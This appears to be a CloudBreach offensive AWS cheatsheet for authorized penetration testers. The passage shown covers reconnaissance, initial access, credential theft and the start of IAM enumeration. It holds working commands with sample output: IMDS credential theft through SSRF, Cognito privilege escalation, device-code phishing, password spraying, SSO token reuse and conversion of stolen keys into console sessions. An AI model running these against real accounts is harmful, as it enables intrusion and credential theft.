<p align="center">
  <img src="https://cloudbreach.io/_next/image?q=75&url=%2FCloudBreach_logo.png&w=3840" alt="CloudBreach" width="420">
</p>

# Offensive AWS Security Cheatsheet

A methodology-ordered reference for offensive testing of Amazon Web Services accounts, AWS Organizations, and IAM Identity Center environments. Commands are grouped by the engagement stage they belong to: **Recon → Initial Access → Authentication & Credentials → Enumeration → Privilege Escalation → Lateral Movement → Data Exfiltration → Persistence**.

> **Authorized use only.** This material is for security professionals operating under an explicit, written scope of work (penetration test, red team, or research in an account you own). Running these techniques against accounts or resources you do not have permission to test is illegal in most jurisdictions. AWS allows customers to test their own resources for a published list of services without prior approval, but DoS / stress testing has its own policy and other customers' resources are never in scope. Stay inside scope, log your actions, and use common sense.

> **Tooling note:** Everything below assumes **AWS CLI v2**. Platform defaults have moved: new S3 buckets block public access and disable ACLs (since April 2023), **IMDSv2** is the default on current AMIs and instance types, **EKS access entries** are replacing the `aws-auth` ConfigMap, IAM Identity Center sign-in from the CLI uses **PKCE** by default (CLI ≥ 2.22, device code still available), `aws login` gives console-backed CLI sessions (CLI ≥ 2.32), and Organizations has **centralized root access** (`sts:AssumeRoot`) and **resource control policies (RCPs)** next to SCPs. Older write-ups that rely on IMDSv1, bucket ACLs, or retired services may no longer apply as written.

> **About the sample output:** All sample output below uses fictional, redacted values (AWS documentation account IDs such as `123456789012`, `target.com` placeholders, `...EXAMPLE` keys, truncated tokens, dummy secrets). It illustrates the *shape* of real responses so you can recognize results — it is not real data.

> **Conventions:** `123456789012` = target account, `111122223333` = the organization's management account, `444455556666` = another member account, `999988887777` = an account **you** control (`--profile assessor`). Lines marked **⚠️** change state in the client's account: agree them in scope, save the original value first, tag what you create, and remove it afterwards.

---

## Table of Contents

1. [Reconnaissance (Unauthenticated / OSINT)](#1-reconnaissance-unauthenticated--osint)
2. [Initial Access](#2-initial-access)
3. [Authentication & Credential Handling](#3-authentication--credential-handling)
4. [Enumeration (Authenticated)](#4-enumeration-authenticated)
5. [Privilege Escalation](#5-privilege-escalation)
6. [Lateral Movement](#6-lateral-movement)
7. [Data Exfiltration](#7-data-exfiltration)
8. [Persistence & Backdoors](#8-persistence--backdoors)
9. [Tooling Reference](#tooling-reference)
10. [Defensive / Detection Notes](#defensive--detection-notes)
11. [References](#references)

---

<br>

## 1. Reconnaissance (Unauthenticated / OSINT)

Map the target's AWS footprint, account IDs, public buckets, shared snapshots, and valid principal names before touching anything that logs in the target account.

### Quick commands

```bash
dig +short CNAME assets.target.com                     # *.s3.amazonaws.com / *.cloudfront.net / *.elb.amazonaws.com = AWS-hosted
curl -sI https://target-backups.s3.amazonaws.com | grep -iE "^HTTP|x-amz-bucket-region"
aws s3 ls s3://target-backups --no-sign-request
aws s3api get-bucket-acl --bucket target-backups --no-sign-request
aws s3api get-bucket-policy --bucket target-backups --no-sign-request
```

```bash
cloud_enum -k target -k target-corp --disable-azure --disable-gcp
s3scanner -bucket-file candidates.txt -enumerate
trufflehog github --org=target-corp --results=verified,unknown
```

```bash
# Account ID from any access key ID you find (no call to the target account)
aws sts get-access-key-info --access-key-id AKIAIOSFODNN7EXAMPLE --profile assessor
```

### Service fingerprints (DNS suffixes worth pivoting on)

| Suffix | Service |
|---|---|
| `<bucket>.s3.amazonaws.com`, `<bucket>.s3.<region>.amazonaws.com`, `<bucket>.s3-website-<region>.amazonaws.com` | S3 buckets and static website endpoints |
| `<id>.cloudfront.net` | CloudFront distributions (check the origin for a direct, unprotected path) |
| `<id>.execute-api.<region>.amazonaws.com` | API Gateway |
| `<id>.lambda-url.<region>.on.aws` | Lambda function URLs (often `AuthType NONE`) |
| `<name>.<region>.elb.amazonaws.com` | Load balancers |
| `<env>.<region>.elasticbeanstalk.com` | Elastic Beanstalk environments |
| `<alias>.awsapps.com/start` | IAM Identity Center access portal |
| `<alias>.signin.aws.amazon.com/console` | IAM user console sign-in (alias or account ID) |
| `<domain>.auth.<region>.amazoncognito.com` | Cognito hosted UI |
| `<id>.<region>.rds.amazonaws.com`, `<domain>.<region>.es.amazonaws.com` | RDS and OpenSearch endpoints |
| `<id>.amplifyapp.com`, `<id>.<region>.awsapprunner.com` | Amplify and App Runner apps |

### Public resource discovery (dorking)

| Query | Description |
|---|---|
| `site:github.com "target.com" (AKIA OR aws_secret_access_key)` | Leaked long-term keys in public repos, gists, and commit history. |
| `site:s3.amazonaws.com "target"` | Indexed bucket contents tied to the target. |
| `"target" inurl:execute-api` / `inurl:lambda-url` | Exposed API Gateway stages and function URLs. |
| `"arn:aws:iam::" "target"` | Role and user ARNs (and therefore account IDs) in docs, issues, and Terraform. |

### S3 bucket checks

**Does the bucket exist, and where?**

```bash
curl -sI https://target-backups.s3.amazonaws.com | grep -iE "^HTTP|x-amz-bucket-region"
```

_Sample output:_

```text
HTTP/1.1 403 Forbidden
x-amz-bucket-region: eu-west-1
```

> `403` = exists but private. `404 NoSuchBucket` = the name is free — if a CNAME still points at it, that is a subdomain takeover. `200` = publicly listable. The region header is returned even on `403`.

**Anonymous list, read, and old versions:**

```bash
aws s3 ls s3://target-public-assets --no-sign-request --recursive --human-readable --summarize
aws s3 sync s3://target-public-assets ./loot/target-public-assets --no-sign-request --exclude "*" --include "*.env" --include "*.sql*" --include "*.bak"
aws s3api list-object-versions --bucket target-public-assets --no-sign-request \
  --query '{Old:Versions[?IsLatest==`false`].[Key,VersionId,LastModified],Deleted:DeleteMarkers[].[Key,VersionId]}'
aws s3api get-object --bucket target-public-assets --key config/.env \
  --version-id "3HL4kqtJlcpXroDTDmJ.rYWIsF0XEXAMPLE" ./loot/env.previous --no-sign-request
```

_Sample output of `aws s3 ls`:_

```text
2026-05-12 09:02:51    2.0 KiB config/.env
2026-06-01 02:14:09  976.6 MiB backups/db-2026-06-01.sql.gz
2026-04-30 13:44:00   14.2 KiB static/app.js

Total Objects: 3
   Total Size: 976.6 MiB
```

> Deleted secrets often survive as non-current versions. A file removed "from the bucket" is still one `--version-id` away when versioning is on.

**"Any authenticated AWS user" exposure** — repeat the same calls with credentials from your own account. A bucket that denies anonymous access but answers here trusts every AWS customer:

```bash
aws s3 ls s3://target-backups --profile assessor
```

### Account ID discovery

```bash
# 1. From an access key ID (leaked key, presigned URL, log line). Recorded only in YOUR account's CloudTrail.
aws sts get-access-key-info --access-key-id AKIAIOSFODNN7EXAMPLE --profile assessor

# 2. Fully offline: the account ID is encoded in the key ID itself (keys issued since 2019)
python3 -c 'import base64,sys;k=sys.argv[1];print(str((int.from_bytes(base64.b32decode(k[4:])[:6],"big")&0x7fffffffff80)>>7).zfill(12))' ASIAQNZGKIQY56JQ7WML

# 3. From a bucket you can reach, by brute-forcing the s3:ResourceAccount condition digit by digit
s3-account-search --profile assessor arn:aws:iam::999988887777:role/s3-account-search s3://target-public-assets

# 4. Does an account alias exist?  (302 = yes, 404 = no)
curl -s -o /dev/null -w "%{http_code}\n" https://target-corp.signin.aws.amazon.com/console
```

_Sample output of (1) and (2):_

```text
{
    "Account": "123456789012"
}
029608264753
```

> Public snapshots, AMIs, and shared resources also carry an `OwnerId`. Account IDs are not secret, but every cross-account technique below needs one.

### Validate principals without touching the target's logs

IAM refuses to save a role trust policy that names a principal which does not exist. Probing from a role in **your own** account confirms users and roles in the target account, and nothing is recorded on the target side.

```bash
aws iam create-role --role-name enum-probe --profile assessor --assume-role-policy-document \
  '{"Version":"2012-10-17","Statement":[{"Effect":"Deny","Principal":{"AWS":"arn:aws:iam::123456789012:root"},"Action":"sts:AssumeRole"}]}'

aws iam update-assume-role-policy --role-name enum-probe --profile assessor --policy-document \
  '{"Version":"2012-10-17","Statement":[{"Effect":"Deny","Principal":{"AWS":"arn:aws:iam::123456789012:role/Jenkins"},"Action":"sts:AssumeRole"}]}'
```

_Sample output (principal does not exist):_

```text
An error occurred (MalformedPolicyDocument) when calling the UpdateAssumeRolePolicy operation: Invalid principal in policy: "AWS":"arn:aws:iam::123456789012:role/Jenkins"
```

> No error = the principal exists. Automate with a wordlist: Pacu `run iam__enum_roles --account-id 123456789012 --word-list roles.txt` / `iam__enum_users`, or `quiet-riot --scan 5 --account-id 123456789012 --wordlist roles.txt`. Role names worth guessing first: `OrganizationAccountAccessRole`, `AWSControlTowerExecution`, `terraform`, `github-actions`, `jenkins`, `admin`, and service-linked roles (they reveal which services are in use).

### Public snapshots, AMIs, and documents

Snapshots and images are shared per region, so loop over regions for full coverage.

```bash
aws ec2 describe-snapshots --owner-ids 123456789012 --restorable-by-user-ids all --region eu-west-1 --profile assessor \
  --query 'Snapshots[].[SnapshotId,VolumeSize,StartTime,Description]' --output table
aws ec2 describe-images --owners 123456789012 --executable-users all --region eu-west-1 --profile assessor \
  --query 'Images[].[ImageId,Name,CreationDate]' --output table
aws rds describe-db-snapshots --snapshot-type public --include-public --region eu-west-1 --profile assessor \
  --query 'DBSnapshots[?contains(DBSnapshotArn,`:123456789012:`)].[DBSnapshotIdentifier,Engine,SnapshotCreateTime]' --output table
aws rds describe-db-cluster-snapshots --snapshot-type public --include-public --region eu-west-1 --profile assessor \
  --query 'DBClusterSnapshots[?contains(DBClusterSnapshotArn,`:123456789012:`)].DBClusterSnapshotIdentifier'
aws ssm list-documents --filters Key=Owner,Values=Public --region eu-west-1 --profile assessor \
  --query 'DocumentIdentifiers[?Owner==`123456789012`].[Name,DocumentType]' --output table
```

_Sample output of `describe-snapshots`:_

```text
---------------------------------------------------------------------------------------
|                                  DescribeSnapshots                                  |
+------------------------+------+---------------------------+-------------------------+
|  snap-0a1b2c3d4e5f6xxxx|  100 |  2026-03-14T01:12:44.000Z |  web-prod-01 pre-upgrade |
|  snap-0f6e5d4c3b2a1xxxx|  500 |  2025-11-02T23:40:10.000Z |  dc01 migration copy     |
+------------------------+------+---------------------------+-------------------------+
```

```bash
# All regions in one pass
for r in $(aws ec2 describe-regions --query 'Regions[].RegionName' --output text --profile assessor); do
  aws ec2 describe-snapshots --owner-ids 123456789012 --restorable-by-user-ids all --region "$r" --profile assessor \
    --query 'Snapshots[].[SnapshotId,VolumeSize,Description]' --output text | sed "s/^/$r\t/"
done
```

### Secrets and identity harvesting

- Scan the organization's public code, container images, and buckets: `trufflehog github --org=target-corp`, `trufflehog s3 --bucket=target-public-assets`, `trufflehog docker --image target/app:latest`. Verification calls AWS with the found key — see the canary note in section 2 before you let a tool do that for you.
- IAM user names follow the same patterns as mailboxes and Git handles; role names leak through Terraform, CloudFormation templates, CI configuration, and error messages.
- Front-end JavaScript regularly holds Cognito identity pool IDs (`eu-west-1:<uuid>`), user pool client IDs, API Gateway URLs, and AppSync API keys.

---

<br>

## 2. Initial Access

Validate initial access paths such as leaked keys, metadata-service exposure in workloads, Cognito misconfigurations, Identity Center sign-in flows, and over-trusting CI/CD roles within the approved scope.

### Quick commands

```bash
aws configure --profile target                 # long-term key pair (AKIA...)
aws sts get-caller-identity --profile target
```

```bash
# Temporary credentials (ASIA...) always need all three values
export AWS_ACCESS_KEY_ID=ASIAIOSFODNN7EXAMPLE
export AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY
export AWS_SESSION_TOKEN=IQoJb3JpZ2luX2VjE...
aws sts get-caller-identity
```

_Sample output:_

```text
{
    "UserId": "AIDAIOSFODNN7EXAMPLE",
    "Account": "123456789012",
    "Arn": "arn:aws:iam::123456789012:user/dev-anna"
}
```

> `sts:GetCallerIdentity` needs no permissions and cannot be denied by policy, so it always works on live keys — and it is always written to the account's CloudTrail.

### Reading what you found

| Prefix | Meaning |
|---|---|
| `AKIA` | Long-term access key of an IAM user (or root). No expiry until rotated. |
| `ASIA` | Temporary STS credentials; useless without the session token. |
| `AIDA` / `AROA` | Unique ID of an IAM user / role (appears in `UserId` and logs; not a credential). |
| `AIPA` / `ANPA` / `AGPA` | Instance profile / managed policy / group ID. |
| `ABSK` | Amazon Bedrock long-term API key (an IAM service-specific credential behind a `BedrockAPIKey-*` user). |

> **Check for canaries before the first call.** Honey-token keys alert on any use, including `GetCallerIdentity`. Decode the account ID offline (section 1) and compare it with what you know about the target; TruffleHog flags known canary accounts without calling AWS, and Pacu has `iam__detect_honeytokens`. A key whose account ID is not the client's is out of scope anyway.

### Workload compromise → cloud credentials

SSRF, file read, or code execution in an application running on AWS usually turns into role credentials. The fetch commands are in [section 3](#3-authentication--credential-handling); the quick test for SSRF is IMDSv1:

```bash
curl -s "https://app.target.com/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
```

> A role name in the response means IMDSv1 is enabled — request the same path plus the role name for the keys. An empty `401` means IMDSv2 only: you then need control of the HTTP method and headers (or code execution) to proceed.

### Amazon Cognito misconfigurations

**Identity pool that hands credentials to unauthenticated visitors:**

```bash
ID=$(aws cognito-identity get-id --identity-pool-id "eu-west-1:1a2b3c4d-5e6f-4a7b-8c9d-0e1f2axxxxxx" \
  --region eu-west-1 --no-sign-request --query IdentityId --output text)
aws cognito-identity get-credentials-for-identity --identity-id "$ID" --region eu-west-1 --no-sign-request
```

_Sample output:_

```text
{
    "IdentityId": "eu-west-1:9f8e7d6c-5b4a-4c3d-9e8f-7a6b5cxxxxxx",
    "Credentials": {
        "AccessKeyId": "ASIAIOSFODNN7EXAMPLE",
        "SecretKey": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
        "SessionToken": "IQoJb3JpZ2luX2VjE...TRUNCATED...",
        "Expiration": "2026-06-17T10:14:02+00:00"
    }
}
```

**User pool with open self-registration and writable attributes** (⚠️ creates a user in the client's pool):

```bash
aws cognito-idp sign-up --client-id 1h57kf5cpq17m0eml12EXAMPLE --username tester@yourdomain.com --password 'Assess-2026!x' \
  --user-attributes Name=email,Value=tester@yourdomain.com --region eu-west-1 --no-sign-request
aws cognito-idp confirm-sign-up --client-id 1h57kf5cpq17m0eml12EXAMPLE --username tester@yourdomain.com \
  --confirmation-code 123456 --region eu-west-1 --no-sign-request
aws cognito-idp initiate-auth --auth-flow USER_PASSWORD_AUTH --client-id 1h57kf5cpq17m0eml12EXAMPLE \
  --auth-parameters USERNAME=tester@yourdomain.com,PASSWORD='Assess-2026!x' --region eu-west-1 --no-sign-request

aws cognito-idp get-user --access-token "$ACCESS_TOKEN" --region eu-west-1 --no-sign-request
aws cognito-idp update-user-attributes --access-token "$ACCESS_TOKEN" \
  --user-attributes Name=custom:role,Value=admin --region eu-west-1 --no-sign-request

# Trade the ID token for the identity pool's *authenticated* role
aws cognito-identity get-id --identity-pool-id "eu-west-1:1a2b3c4d-5e6f-4a7b-8c9d-0e1f2axxxxxx" --region eu-west-1 --no-sign-request \
  --logins "cognito-idp.eu-west-1.amazonaws.com/eu-west-1_EXAMPLE=$ID_TOKEN"
```

> Things to test: sign-up enabled on a pool meant to be invite-only, app clients with write access to `custom:*` attributes the back end trusts (role, tenant, `email` without re-verification), and an authenticated role far broader than the application needs.

### IAM Identity Center device-code sign-in (approved simulations)

The OAuth device flow lets one device start a sign-in that a user approves on another. In an approved phishing simulation the operator starts the flow and the in-scope user approves it on the real AWS page, MFA included.

```bash
REGION=eu-west-1
START_URL=https://target.awsapps.com/start

aws sso-oidc register-client --client-name "assessment" --client-type public --region $REGION
aws sso-oidc start-device-authorization --client-id "$CLIENT_ID" --client-secret "$CLIENT_SECRET" \
  --start-url "$START_URL" --region $REGION
# after the user approves verificationUriComplete:
aws sso-oidc create-token --client-id "$CLIENT_ID" --client-secret "$CLIENT_SECRET" --device-code "$DEVICE_CODE" \
  --grant-type "urn:ietf:params:oauth:grant-type:device_code" --region $REGION
```

_Sample output of `start-device-authorization`:_

```text
{
    "deviceCode": "Zm9vYmFyLXRydW5jYXRlZC1kZXZpY2UtY29kZQ...xxxxxx",
    "userCode": "QWRT-HJKL",
    "verificationUri": "https://device.sso.eu-west-1.amazonaws.com/",
    "verificationUriComplete": "https://device.sso.eu-west-1.amazonaws.com/?user_code=QWRT-HJKL",
    "expiresIn": 600,
    "interval": 1
}
```

> The resulting `accessToken` lists accounts and mints role credentials (section 3). Record approvals, timestamps, and source IPs for the report. Defenders see `sso-oidc:CreateToken` with the device-code grant type. The newer `aws login --remote` cross-device flow has the same weakness: the user signs in on the real console page and pastes a verification code back; it shows up as `AuthorizeOAuth2Access` / `CreateOAuth2Token` sign-in events.

### Console password spraying (IAM users)

```bash
GoAWSConsoleSpray -a 123456789012 -u users.txt -p passwords.txt
```

> IAM has no account-lockout setting, but every failed attempt is a `ConsoleLogin` failure event in CloudTrail and AWS throttles noisy sources. One password per round, agreed with the client. Root and Identity Center users sign in elsewhere — this only covers IAM users.

### CI/CD federation that trusts too much

A role that trusts `token.actions.githubusercontent.com` (or GitLab, Bitbucket, Terraform Cloud) with a missing or wildcarded `sub` condition can be assumed from a pipeline in **any** repository.

```bash
# From a workflow you control (needs `permissions: id-token: write`)
aws sts assume-role-with-web-identity --role-arn arn:aws:iam::123456789012:role/github-deploy \
  --role-session-name oidc-test --web-identity-token "$OIDC_JWT"

# With IAM read access: list the candidates and their conditions
aws iam list-roles --output text --query \
  'Roles[?contains(to_string(AssumeRolePolicyDocument),`oidc`) || contains(to_string(AssumeRolePolicyDocument),`githubusercontent`)].[RoleName,to_string(AssumeRolePolicyDocument.Statement[].Condition)]'
```

### AMI name confusion (whoAMI)

Automation that looks up "the newest AMI matching this name" without pinning an owner will launch whatever public image wins the match — including one published by an outsider. Run the same lookup the pipeline runs and see who owns the winner:

```bash
aws ec2 describe-images --filters "Name=name,Values=ubuntu/images/hvm-ssd/ubuntu-jammy-22.04-amd64-server-*" \
  --query 'reverse(sort_by(Images,&CreationDate))[:5].[CreationDate,OwnerId,ImageOwnerAlias,Name]' --output table
aws ec2 get-allowed-images-settings        # is the account-level Allowed AMIs guardrail on?
```

> Evidence for the finding is the lookup itself: a name-only `DescribeImages` (in Terraform, `most_recent = true` with no `owners`) plus a result set where any account can place the newest image. Publishing a look-alike AMI to prove it is a production change — agree it explicitly.

### Loot from public snapshots

```bash
# Restore a public/shared snapshot into your own account and mount it on your own instance
aws ec2 create-volume --snapshot-id snap-0a1b2c3d4e5f6xxxx --availability-zone eu-west-1a --profile assessor
# or download it straight to disk through the EBS direct APIs
dsnap --profile assessor --region eu-west-1 get snap-0a1b2c3d4e5f6xxxx
```

---

<br>

## 3. Authentication & Credential Handling

Load keys, session tokens, role sessions, and Identity Center tokens into the right tooling context, and collect credentials from compromised workloads.

### Quick commands

```bash
aws configure list                               # which credential source is in use right now
aws configure list-profiles
aws sts get-caller-identity
aws configure export-credentials --format env    # print the active credentials (SSO, assumed role, process) as export lines
```

```bash
aws sts assume-role --role-arn arn:aws:iam::444455556666:role/AuditRole --role-session-name assess
aws sts get-session-token --serial-number arn:aws:iam::123456789012:mfa/dev-anna --token-code 123456
aws sts decode-authorization-message --encoded-message "$ENCODED" --query DecodedMessage --output text | jq .
```

### Profiles and role chaining

```ini
# ~/.aws/config
[profile target]
region = eu-west-1
output = json

[profile target-prod]
role_arn = arn:aws:iam::444455556666:role/OrganizationAccountAccessRole
source_profile = target
role_session_name = assess
# external_id = <value>                                  # when the trust policy requires sts:ExternalId
# mfa_serial  = arn:aws:iam::123456789012:mfa/dev-anna   # when it requires MFA
```

```bash
aws sts get-caller-identity --profile target-prod
```

_Sample output:_

```text
{
    "UserId": "AROAIOSFODNN7EXAMPLE:assess",
    "Account": "444455556666",
    "Arn": "arn:aws:sts::444455556666:assumed-role/OrganizationAccountAccessRole/assess"
}
```

**Assume a role straight into environment variables:**

```bash
eval $(aws sts assume-role --role-arn arn:aws:iam::444455556666:role/AuditRole --role-session-name assess \
  --query 'Credentials.[AccessKeyId,SecretAccessKey,SessionToken]' --output text |
  awk '{print "export AWS_ACCESS_KEY_ID="$1" AWS_SECRET_ACCESS_KEY="$2" AWS_SESSION_TOKEN="$3}')
```

> A session obtained by chaining one role into another is capped at one hour. The session name you choose is written to CloudTrail on every call — pick one the client can recognize.

### Decode "AccessDenied" messages

Some services return an encoded blob instead of the reason. Decoding it shows the exact action, resource, and whether an explicit deny or a missing allow stopped you.

```bash
aws sts decode-authorization-message --encoded-message "$ENCODED" --query DecodedMessage --output text | jq '{allowed,explicitDeny,action:.context.action,resource:.context.resource}'
```

_Sample output:_

```text
{
  "allowed": false,
  "explicitDeny": true,
  "action": "ec2:RunInstances",
  "resource": "arn:aws:ec2:eu-west-1:123456789012:instance/*"
}
```

### Instance Metadata Service (IMDS) — EC2 role credentials

From inside a compromised instance (or through SSRF that lets you set the method and headers):

```bash
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
ROLE=$(curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/)
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" "http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE"
```

_Sample output:_

```text
{
  "Code": "Success",
  "LastUpdated": "2026-06-17T09:14:02Z",
  "Type": "AWS-HMAC",
  "AccessKeyId": "ASIAIOSFODNN7EXAMPLE",
  "SecretAccessKey": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
  "Token": "IQoJb3JpZ2luX2VjE...TRUNCATED...",
  "Expiration": "2026-06-17T15:28:11Z"
}
```

```bash
# Account ID, region, instance ID, AMI
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/dynamic/instance-identity/document
# Bootstrap script: passwords, join secrets, repo tokens
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/user-data
```

> IMDSv1 is the same paths with a plain `GET` and no token. Using instance credentials from outside AWS raises GuardDuty `UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS`; from another AWS account it raises the `.InsideAWS` variant. Running your calls from the compromised instance itself avoids both and is also the more realistic test.

### Containers, Kubernetes, and serverless

```bash
# ECS / Fargate / CodeBuild: task role
curl -s "http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI"

# EKS Pod Identity: credentials from the node-local agent
curl -s -H "Authorization: $(cat $AWS_CONTAINER_AUTHORIZATION_TOKEN_FILE)" "$AWS_CONTAINER_CREDENTIALS_FULL_URI"

# EKS IRSA: trade the projected service-account token for the role
aws sts assume-role-with-web-identity --role-arn "$AWS_ROLE_ARN" --role-session-name irsa \
  --web-identity-token "file://$AWS_WEB_IDENTITY_TOKEN_FILE"

# CloudShell: same container-credential mechanism, token in an environment variable
curl -s -H "Authorization: $AWS_CONTAINER_AUTHORIZATION_TOKEN" "$AWS_CONTAINER_CREDENTIALS_FULL_URI"

# Lambda: the role's keys are plain environment variables
env | grep -E '^AWS_(ACCESS_KEY_ID|SECRET_ACCESS_KEY|SESSION_TOKEN)='
tr '\0' '\n' < /proc/self/environ | grep '^AWS_'        # same thing through a file-read bug

# Lambda runtime API: the event being processed (headers, tokens, payloads of the current request)
curl -s "http://$AWS_LAMBDA_RUNTIME_API/2018-06-01/runtime/invocation/next"
```

> On EKS and ECS-on-EC2, also try the node's IMDS from inside the container: a hop limit above 1 or `hostNetwork: true` exposes the **node** role. On ECS with the EC2 launch type the instance role is enough to obtain the credentials of every other task on that host (the "ECScape" research) — treat one compromised task as all tasks on the node.

### Credentials on a compromised host

| Location | What it holds |
|---|---|
| `~/.aws/credentials`, `~/.aws/config` | Long-term keys, role chains, `credential_process` commands, SSO settings. |
| `~/.aws/sso/cache/*.json` | Identity Center **access tokens** (and refresh tokens) — usable from anywhere until they expire. |
| `~/.aws/cli/cache/*.json` | Cached assumed-role credentials. |
| `~/.aws/login/cache/` | Sessions created by `aws login`. |
| Environment, `/proc/<pid>/environ`, `.env`, CI variables | `AWS_ACCESS_KEY_ID` / `AWS_SECRET_ACCESS_KEY` / `AWS_SESSION_TOKEN`. |
| `terraform.tfstate`, `*.tfvars`, `.boto`, `~/.s3cfg` | Keys and every secret Terraform has ever created, in clear text. |
| `~/.kube/config`, `~/.docker/config.json` | EKS cluster contexts and registry logins. |
| `%USERPROFILE%\.aws\` | The same files on Windows. |

### Reusing an Identity Center access token

```bash
SSO_TOKEN=$(jq -r 'select(.accessToken) | .accessToken' ~/.aws/sso/cache/*.json | head -1)
aws sso list-accounts --access-token "$SSO_TOKEN" --region eu-west-1 --output table
aws sso list-account-roles --access-token "$SSO_TOKEN" --account-id 444455556666 --region eu-west-1
aws sso get-role-credentials --access-token "$SSO_TOKEN" --account-id 444455556666 --role-name AdministratorAccess --region eu-west-1
```

_Sample output of `list-accounts`:_

```text
--------------------------------------------------------------
|                        ListAccounts                        |
+--------------+----------------------+----------------------+
|  accountId   |     accountName      |     emailAddress     |
+--------------+----------------------+----------------------+
|  111122223333|  target-management   |  aws-root@target.com |
|  444455556666|  target-prod         |  aws-prod@target.com |
|  123456789012|  target-dev          |  aws-dev@target.com  |
+--------------+----------------------+----------------------+
```

> `--region` is the region of the Identity Center instance, not of the workloads. One token covers every account and permission set assigned to that user.

### CLI credentials → console session

Temporary credentials (`ASIA...`) can be exchanged for a console sign-in URL. With long-term user keys, call `sts get-federation-token` or assume a role first.

```bash
SESSION=$(jq -nc --arg a "$AWS_ACCESS_KEY_ID" --arg s "$AWS_SECRET_ACCESS_KEY" --arg t "$AWS_SESSION_TOKEN" \
  '{sessionId:$a,sessionKey:$s,sessionToken:$t}')
SIGNIN=$(curl -sG https://signin.aws.amazon.com/federation --data-urlencode "Action=getSigninToken" \
  --data-urlencode "Session=$SESSION" | jq -r .SigninToken)
echo "https://signin.aws.amazon.com/federation?Action=login&Issuer=assessment&Destination=https%3A%2F%2Fconsole.aws.amazon.com%2F&SigninToken=$SIGNIN"
```

> The console often shows what the API hides behind a missing `List*` permission, and screenshots from it make clear evidence. `aws_consoler` wraps the same exchange.

---

<br>

## 4. Enumeration (Authenticated)

Inventory identities, policies, accounts, resources, and stored secrets to identify reachable attack paths. Start with what the current principal can do, then widen.

### Quick commands

```bash
aws sts get-caller-identity
aws iam list-attached-user-policies --user-name dev-anna
aws iam list-user-policies --user-name dev-anna
aws iam list-groups-for-user --user-name dev-anna
aws iam get-account-authorization-details > gaad.json
aws organizations describe-organization
```

```bash
aws ec2 describe-instances --output table --query \
  'Reservations[].Instances[].{ID:InstanceId,Name:Tags[?Key==`Name`]|[0].Value,State:State.Name,Private:PrivateIpAddress,Public:PublicIpAddress,Profile:IamInstanceProfile.Arn,IMDS:MetadataOptions.HttpTokens}'
aws s3api list-buckets --query 'Buckets[].Name' --output text
aws lambda list-functions --query 'Functions[].[FunctionName,Runtime,Role]' --output table
aws secretsmanager list-secrets --query 'SecretList[].Name' --output text
aws ssm describe-parameters --query 'Parameters[].[Name,Type]' --output table
```

```bash
cloudfox aws --profile target all-checks
pacu --session target --module-name iam__enum_permissions --exec
```

> Pacu needs a session that holds the keys: start `pacu` once, name the session `target`, and run `import_keys target` to load the CLI profile. After that the one-line form above works for every module.

### Who am I and what can I do

```bash
aws iam get-user                                             # own user: tags, permissions boundary, password last used
aws iam list-attached-user-policies --user-name dev-anna     # managed policies
aws iam list-user-policies --user-name dev-anna              # inline policy names
aws iam get-user-policy --user-name dev-anna --policy-name inline-dev
aws iam list-groups-for-user --user-name dev-anna            # then list-attached-group-policies / list-group-policies
aws iam list-access-keys --user-name dev-anna
```

_Sample output of `list-attached-user-policies`:_

```text
{
    "AttachedPolicies": [
        { "PolicyName": "ReadOnlyAccess", "PolicyArn": "arn:aws:iam::aws:policy/ReadOnlyAccess" },
        { "PolicyName": "dev-deploy", "PolicyArn": "arn:aws:iam::123456789012:policy/dev-deploy" }
    ]
}
```

```bash
VER=$(aws iam get-policy --policy-arn arn:aws:iam::123456789012:policy/dev-deploy --query Policy.DefaultVersionId --output text)
aws iam get-policy-version --policy-arn arn:aws:iam::123456789012:policy/dev-deploy --version-id "$VER" --query PolicyVersion.Document
aws iam list-policy-versions --policy-arn arn:aws:iam::123456789012:policy/dev-deploy     # older versions are often broader
```

_Sample output of `get-policy-version`:_

```text
{
    "Version": "2012-10-17",
    "Statement": [
        { "Effect": "Allow", "Action": ["lambda:*", "iam:PassRole"], "Resource": "*" },
        { "Effect": "Allow", "Action": "iam:CreatePolicyVersion", "Resource": "arn:aws:iam::123456789012:policy/dev-*" }
    ]
}
```

For a role session, the same three questions apply to the role:

```bash
aws iam list-attached-role-policies --role-name AppServerRole
aws iam list-role-policies --role-name AppServerRole
aws iam get-role-policy --role-name AppServerRole --policy-name inline-s3
aws iam get-role --role-name AppServerRole --query 'Role.[AssumeRolePolicyDocument,PermissionsBoundary]'
```

**Ask IAM directly** (needs `iam:SimulatePrincipalPolicy`; an approximation — conditions and resource policies need extra input):

```bash
aws iam simulate-principal-policy --policy-source-arn arn:aws:iam::123456789012:user/dev-anna \
  --action-names iam:PassRole iam:CreateAccessKey iam:CreatePolicyVersion iam:AttachUserPolicy iam:PutUserPolicy \
                 iam:UpdateAssumeRolePolicy sts:AssumeRole lambda:UpdateFunctionCode lambda:CreateFunction \
                 ec2:RunInstances ssm:SendCommand ssm:StartSession secretsmanager:GetSecretValue \
  --query 'EvaluationResults[?EvalDecision==`allowed`].EvalActionName' --output text
```

_Sample output:_

```text
iam:PassRole    iam:CreatePolicyVersion    lambda:UpdateFunctionCode    lambda:CreateFunction
```

**No IAM read access?** Brute-force by calling read-only APIs and noting which answer. Loud (hundreds of `AccessDenied` events) but changes nothing:

```bash
./enumerate-iam.py --access-key AKIAIOSFODNN7EXAMPLE --secret-key wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY
python3 ./AWSPEAS.py --profile target --out-json-path awspeas.json
pacu --session target --module-name iam__bruteforce_permissions --exec
```

### The whole IAM picture in one call

